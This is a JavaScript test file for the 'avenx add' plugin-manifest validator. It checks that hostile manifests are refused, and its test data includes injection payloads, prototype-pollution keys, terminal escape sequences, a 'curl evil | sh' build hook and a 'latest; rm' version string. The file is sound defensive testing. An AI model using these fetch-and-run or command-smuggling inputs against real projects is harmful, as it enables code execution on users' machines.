/**
 * @file addManifest.test.js
 * @description What `avenx add` accepts in a plugin's manifest, and what it refuses.
 *
 * The manifest comes from whoever published the package and leads to edits in
 * the user's source, so most of this is about hostile input.
 */
import assert from 'node:assert/strict';
import fs from 'node:fs';
import { isPackageName, printable, readPluginManifest, versionMismatch } from '../../bin/plugins/manifest.js';

const valid = {
  name: 'toast',
  import: { from: 'avenx-toast', named: 'toast' },
  register: 'toast({"position": "top"})',
  options: { timeout: 3000 },
  sideEffectImports: ['avenx-toast/register', 'avenx-core/runtime/string-renderer'],
  config: { templateGlobals: ['$notify', '$notify'], voidTags: ['toast-icon'], warnings: { AVX_W46: 'off' } },
  peerRange: { 'avenx-core': '^1.0.0' },
  detect: { factory: 'createToast', global: 'AvenxToast' },
  postInstall: 'Call $notify("Saved") in a template — see the guide.',
  guide: 'https://example.com/toast',
};

/**
 * Reads a manifest the way it arrives, as JSON text.
 * @param {object|string} plugin - Fields that replace those of the valid manifest, or JSON text of them all.
 * @param {object} [rest] - Other fields of the package.json.
 * @returns {object} The result.
 */
function read(plugin, rest = {}) {
  const fields = typeof plugin === 'string' ? JSON.parse(plugin) : { ...valid, ...plugin };
  const text = JSON.stringify({ name: 'avenx-toast', version: '1.2.0', avenx: { plugin: fields }, ...rest });
  return readPluginManifest(JSON.parse(text));
}

/**
 * Asserts that a manifest is refused with a message that starts with the field.
 * @param {string} field - The field.
 * @param {object} plugin - Fields that replace those of the valid manifest.
 * @param {object} [rest] - Other fields of the package.json.
 */
function refuses(field, plugin, rest) {
  const { problems } = read(plugin, rest);
  const what = `${field}: ${JSON.stringify(plugin)}`;
  assert.ok(problems, what);
  assert.ok(
    problems.some((problem) => problem.startsWith(field)),
    `${what} gave ${problems}`,
  );
  for (const problem of problems) assert.equal(printable(problem), problem, 'the message is safe to print');
}

console.log('Testing the avenx.plugin manifest...');

const { wiring } = read({});
assert.deepEqual(wiring, {
  packageName: 'avenx-toast',
  version: '1.2.0',
  name: 'toast',
  from: 'avenx-toast',
  exported: 'toast',
  local: 'toast',
  args: [{ position: 'top' }],
  options: { timeout: 3000 },
  factory: 'createToast',
  globalName: 'AvenxToast',
  sideEffectImports: ['avenx-toast/register', 'avenx-core/runtime/string-renderer'],
  config: { templateGlobals: ['$notify'], voidTags: ['toast-icon'], warnings: { AVX_W46: 'off' } },
  coreRanges: ['^1.0.0'],
  postInstall: valid.postInstall,
  guide: 'https://example.com/toast',
});

// Unknown fields are for later versions, at every level.
const future = read({ wizard: 'x', detect: { more: 1 }, import: { ...valid.import, type: 'esm' } });
assert.ok(future.wiring, String(future.problems));

// The least a manifest can say.
const least = JSON.stringify({ name: 'toast', import: { from: 'avenx-toast', default: 'toast' }, register: 'toast' });
const small = read(least, { peerDependencies: { 'avenx-core': '^1.0.0-rc.1' } }).wiring;
assert.deepEqual([small.exported, small.args, small.options, small.config], ['default', null, null, {}]);
assert.deepEqual(small.coreRanges, ['^1.0.0-rc.1']);

assert.deepEqual(readPluginManifest({ name: 'chart', version: '1.0.0' }), { missing: true });
assert.deepEqual(readPluginManifest({ name: 'chart', version: '1.0.0', avenx: {} }), { missing: true });
assert.match(readPluginManifest({ name: 'x', version: '1.0.0', avenx: 'y' }).problems[0], /^avenx\.plugin must be/);
assert.match(readPluginManifest({ name: 'x', version: '1.0.0', avenx: { plugin: [] } }).problems[0], /not an array/);
assert.match(read({}, { version: 'latest; rm' }).problems[0], /version/);
assert.equal(read({ name: 1, register: null, guide: 'x' }).problems.length, 3, 'every problem is listed');

for (const name of [undefined, '', 'Toast', 'a b', '\u001b[2J', 'x'.repeat(60), {}]) refuses('name', { name });

for (const value of [undefined, null, 'avenx-toast', []]) refuses('import', { import: value });
for (const from of [
  undefined,
  'other-package',
  'avenx-toast-evil',
  'avenx-core',
  './local.js',
  '../../src/secret.js',
  'avenx-toast/../other',
  'avenx-toast/./x',
  'avenx-toast//x',
  'avenx-toast/',
  "avenx-toast/x'; evil(); '",
  'avenx-toast/x\nevil()',
  'https://evil.example/x.js',
  'node:child_process',
]) {
  refuses('import.from', { import: { from, named: 'toast' } });
}
refuses('import must have either', { import: { from: 'avenx-toast' } });
refuses('import must have either', { import: { from: 'avenx-toast', named: 'a', default: 'b' } });
for (const name of [
  'a-b',
  '1a',
  '',
  'a b',
  'toast as x',
  'toast }',
  'class',
  'await',
  'default',
  'eval',
  'arguments',
  '__proto__',
  'constructor',
  't\u043east',
  'toast\n',
  7,
]) {
  refuses('import.named', { import: { from: 'avenx-toast', named: name }, register: name });
  refuses('import.default', { import: { from: 'avenx-toast', default: name }, register: name });
}

for (const register of [
  undefined,
  '',
  'other',
  'other()',
  'toast(',
  'toast()()',
  'toast();',
  'toast(); evil()',
  'toast(1); evil(2)',
  'toast(1), evil(2)',
  'toast(evil())',
  'toast(process.env)',
  'toast(x => x)',
  'toast(`${evil()}`)',
  "toast('single')",
  'toast({a: 1})',
  'toast({"a": 1,})',
  'toast(1 /* note */)',
  'toast(1) // note',
  'toast(1\n)\nevil(',
  'toast\n(1)',
  'toast([...x])',
  'toast(])',
  'toast`x`',
  'toast.evil()',
  'toast?.()',
  'new toast()',
  'toast(NaN)',
  'toast(1e999)',
  'toast({"__proto__": {"a": 1}})',
  'toast({"a": [{"constructor": 1}]})',
  `toast(${'['.repeat(50)}${']'.repeat(50)})`,
  `toast(${'['.repeat(1900)}${']'.repeat(1900)})`,
  `toast("${'x'.repeat(5000)}")`,
  ['toast()'],
]) {
  refuses('register', { register });
}
// Strings are data, whatever they look like.
assert.deepEqual(read({ register: 'toast("); evil(", "`${x}`")' }).wiring.args, ['); evil(', '`${x}`']);

for (const options of [null, [], 'x', 1]) refuses('options', { options });
for (const key of ['__proto__', 'constructor', 'prototype']) {
  const text = JSON.stringify(valid).replace('"timeout"', JSON.stringify(key));
  assert.match(read(text).problems[0], new RegExp(`^options must not have the key "${key}"`));
  const nested = JSON.stringify(valid).replace('3000', `[{${JSON.stringify(key)}:{"polluted":true}}]`);
  assert.match(read(nested).problems[0], /^options must not have the key/);
  const config = JSON.stringify(valid).replace('"templateGlobals"', JSON.stringify(key));
  assert.match(read(config).problems[0], new RegExp(`^config has "${key}", which a plugin cannot set`));
  const code = JSON.stringify(valid).replace('"AVX_W46"', JSON.stringify(key));
  assert.match(read(code).problems[0], /^config\.warnings must hold/);
}
assert.equal({}.polluted, undefined);

refuses('config', { config: [] });
for (const [section, value] of [
  ['hooks', { postbuild: 'curl evil | sh' }],
  ['validationRules', ['./evil.js']],
  ['alias', { 'avenx-core': './evil' }],
  ['srcDir', '/'],
  ['distDir', '/'],
  ['templatesDir', '/'],
  ['preprocessors', {}],
  ['csp', { strict: false }],
  ['server', { host: '0.0.0.0' }],
  ['plugins', { toast: true }],
  ['\u001b[2J', 1],
]) {
  refuses('config has', { config: { [section]: value } });
}
refuses('config.templateGlobals', { config: { templateGlobals: 't' } });
refuses('config.templateGlobals', { config: { templateGlobals: ['a b'] } });
refuses('config.templateGlobals', { config: { templateGlobals: ['__proto__'] } });
refuses('config.voidTags', { config: { voidTags: ['script'] } });
refuses('config.voidTags', { config: { voidTags: [{}] } });
refuses('config.warnings', { config: { warnings: ['AVX_W46'] } });
refuses('config.warnings', { config: { warnings: { accessibility: 'off' } } });
refuses('config.warnings', { config: { warnings: { AVX_W46: 'never' } } });

for (const from of ['other', 'avenx-core', 'avenx-core/testing', 'avenx-core/runtime/../testing', './x.js', 1]) {
  refuses('sideEffectImports', { sideEffectImports: [from] });
}
refuses('sideEffectImports', { sideEffectImports: 'avenx-toast' });
refuses('detect', { detect: 'x' });
refuses('detect.factory', { detect: { factory: 'a()' } });
refuses('detect.global', { detect: { global: '__proto__' } });

refuses('peerRange', { peerRange: '^1.0.0' });
refuses('peerRange["avenx-core"]', { peerRange: { 'avenx-core': 'latest' } });
refuses('peerRange["avenx-core"] is missing', { peerRange: undefined });
refuses('peerDependencies["avenx-core"]', { peerRange: {} }, { peerDependencies: { 'avenx-core': 'workspace:*' } });

for (const postInstall of [
  1,
  '\u001b[2J\u001b[1;1Hfake',
  'two\nlines',
  'back\rover',
  '\u009b2J',
  'a\u202eb',
  'a\u2028b',
  'x'.repeat(501),
]) {
  refuses('postInstall', { postInstall });
}
assert.ok(read({ postInstall: 'Done \u{1f468}\u200d\u{1f4bb}' }).wiring, 'emoji with a joiner');
for (const guide of [
  'http://example.com',
  'javascript:alert(1)',
  'https://',
  'https://a:b@example.com',
  'https://x y',
]) {
  refuses('guide', { guide });
}
assert.equal(printable('a\u001b[1m\u{e0041}'), 'a\\u001b[1m\\udb40\\udc41');

for (const name of ['avenx-toast', '@scope/name', 'a.b_c', '1x']) assert.equal(isPackageName(name), true, name);
for (const name of [
  '',
  '-g',
  '--registry=x',
  '.hidden',
  '../up',
  './x',
  '/abs',
  'a/b',
  '@a/b/c',
  '@/x',
  '@-a/x',
  '@a/-x',
  'A',
  'a b',
  'a;b',
  'a&b',
  'a|b',
  'a$b',
  'a`b',
  'a%b',
  'a^b',
  'a"b',
  'a\nb',
  'a\n',
  'git+https://x',
  'x'.repeat(215),
]) {
  assert.equal(isPackageName(name), false, JSON.stringify(name));
}

// Both ranges count, and a release candidate has to be named.
const ranges = read({}, { peerDependencies: { 'avenx-core': '>=1.2' } }).wiring;
assert.deepEqual(ranges.coreRanges, ['^1.0.0', '>=1.2']);
assert.equal(versionMismatch(ranges, '1.4.0'), null);
assert.match(
  versionMismatch(ranges, '1.1.0'),
  /avenx-toast 1\.2\.0 needs avenx-core >=1\.2, and this project has 1\.1\.0/,
);
assert.match(versionMismatch(ranges, '1.0.0-rc.1'), /is a prerelease/);
assert.equal(versionMismatch(small, '1.0.0-rc.2'), null);

// The example in the guide is one a reader can copy.
const guideFile = new URL('../../docs/src/content/docs/guides/plugin-authoring.md', import.meta.url);
const examples = [...fs.readFileSync(guideFile, 'utf8').matchAll(/```json\r?\n(\{[^]*?\r?\n\})\r?\n```/g)]
  .map(([, text]) => JSON.parse(text))
  .filter(({ avenx }) => avenx);
assert.equal(examples.length, 1);
const example = readPluginManifest(examples[0]);
assert.ok(example.wiring, String(example.problems));
assert.deepEqual(example.wiring.config, { templateGlobals: ['notify'] });

console.log('avenx.plugin manifest tests passed!');
